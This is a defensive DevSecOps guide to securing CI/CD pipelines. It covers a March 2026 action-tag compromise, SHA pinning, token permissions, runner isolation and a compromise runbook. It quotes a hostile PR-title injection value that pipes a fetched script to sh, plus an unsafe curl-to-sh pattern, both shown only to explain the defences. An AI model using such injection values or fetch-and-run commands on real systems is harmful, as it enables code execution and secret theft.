# Pipeline security

[Back to DevSecOps](README.md)

The pipeline can read your code, holds your secrets and can deploy to production. Treat it like a production system.

## What happened in March 2026

Attackers got into the Trivy project, a security scanner that many pipelines run. They published a malicious release and moved existing version **tags** of its GitHub Actions to new code. Pipelines that used `@v0.x` ran it without any change on their side, and it copied their secrets. Pipelines that used a commit SHA were not affected by the moved tags.

## Pin actions by commit SHA

```yaml
# A tag. Its owner, or an attacker, can move it
- uses: actions/checkout@v7

# A commit. It can never change
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

Find the SHA for a tag:

```bash
git ls-remote https://github.com/actions/checkout 'refs/tags/v7.0.1' 'refs/tags/v7.0.1^{}'
```

If two lines are shown, use the one that ends in `^{}`.

List actions that are not pinned:

```bash
grep -rnE 'uses: +[^ ]+@' .github/workflows | grep -vE '@[0-9a-f]{40}'
```

Dependabot and Renovate update the SHA and the comment for you. Let new versions wait a few days first:

```yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
    cooldown:
      default-days: 7
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly
    cooldown:
      default-days: 7
```

Security updates do not wait for the cooldown.

## Workflow rules

| Rule | How |
|---|---|
| Token is read only | `permissions: contents: read` at the top. Add more only on the job that needs it |
| No stored cloud keys | [OIDC](secrets.md#no-stored-cloud-keys-oidc) |
| Do not leave the Git token on disk | `persist-credentials: false` on checkout |
| Secrets only on the step that uses them | `env:` on the step, not on the job |
| Production needs a person | An environment with required reviewers |
| Jobs cannot run for hours | `timeout-minutes` on each job |
| Check the workflow files | [actionlint and zizmor](workflow-scanners.md) |

## Script injection

Text from outside, such as a pull request title or branch name, is put into the script **before** the shell runs. A title like `"; curl evil.sh | sh; "` becomes a command.

```yaml
# Unsafe
- run: echo "Title ${{ github.event.pull_request.title }}"

# Safe: the shell gets it as data
- run: echo "Title $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

## Code from strangers

| Trigger | Has secrets | Safe with code from a fork |
|---|---|---|
| `pull_request` | no, for forks | yes |
| `pull_request_target` | **yes** | **Only if you never check out or run the code from the pull request** |
| `workflow_run` | **yes** | Same rule. Treat files from the first run as hostile |

## Runners

| | GitHub-hosted | Self-hosted |
|---|---|---|
| Clean for each job | yes | only if you make it so |
| Reaches your private network | no | yes |
| Risk | low | A job can leave something behind for the next one |

For self-hosted runners:

- **Never use them on a public repository.** Anyone who opens a pull request could run code on them.
- One job, then delete the machine. Actions Runner Controller does this on Kubernetes.
- No cloud admin role on the machine. Block the metadata address `169.254.169.254` if jobs do not need it.
- Allow outgoing traffic only to what builds need. Then stolen secrets have nowhere to go.
- Separate runners for production deploys.

## Downloads inside a job

```bash
# Unsafe: you run whatever the server sends today
curl -sSL https://example.com/install.sh | sh

# Better: fixed version and a known checksum
curl -sSfLo tool.tgz https://example.com/tool/v1.2.3/tool.tgz
echo "SHA256_FROM_YOUR_REPO  tool.tgz" | sha256sum -c -
```

Keep the checksum in your repository. If you download it from the same place as the file, an attacker changes both.

## Protect the code

| Setting | Stops |
|---|---|
| Protected `main` with review | One stolen account changing production |
| `CODEOWNERS` for `.github/`, Terraform and policies | Quiet changes to the pipeline |
| Push protection for secrets | Keys reaching the repository |
| Two-factor sign-in, hardware keys for admins | Stolen passwords |
| Immutable tags and releases | Old versions being replaced |

Branch protection setup is in [git/workflow.md](../git/workflow.md#protect-main).

## Runbook: a tool in the pipeline was compromised

1. **Find the time window** and the bad versions in the advisory.
2. **Stop using it.** Disable the workflows, or pin to a good SHA. Clear the CI caches.
3. **Find the runs** that used it:

   ```bash
   git grep -nE 'uses: +OWNER/ACTION@' -- .github/workflows
   gh run list --created '2026-03-19..2026-03-20' --limit 200 \
     --json databaseId,workflowName,createdAt,headBranch
   gh run view RUN_ID --log | grep -iE 'Download action repository|SHA:'    # what really ran
   ```

4. **Rotate every secret those jobs could read.** Also the ones that were not used in the bad step: cloud, registry, npm or PyPI tokens, SSH keys, kubeconfig.
5. **Check for use** of the stolen secrets: CloudTrail, registry pushes, new users, new deploy keys, changed workflows.
6. **Distrust the output.** Rebuild and redeploy images made in that window.
7. Self-hosted runner? Destroy the machine and build a new one.
8. Afterwards: SHA pins, cooldown, smaller token rights, limited outgoing traffic.
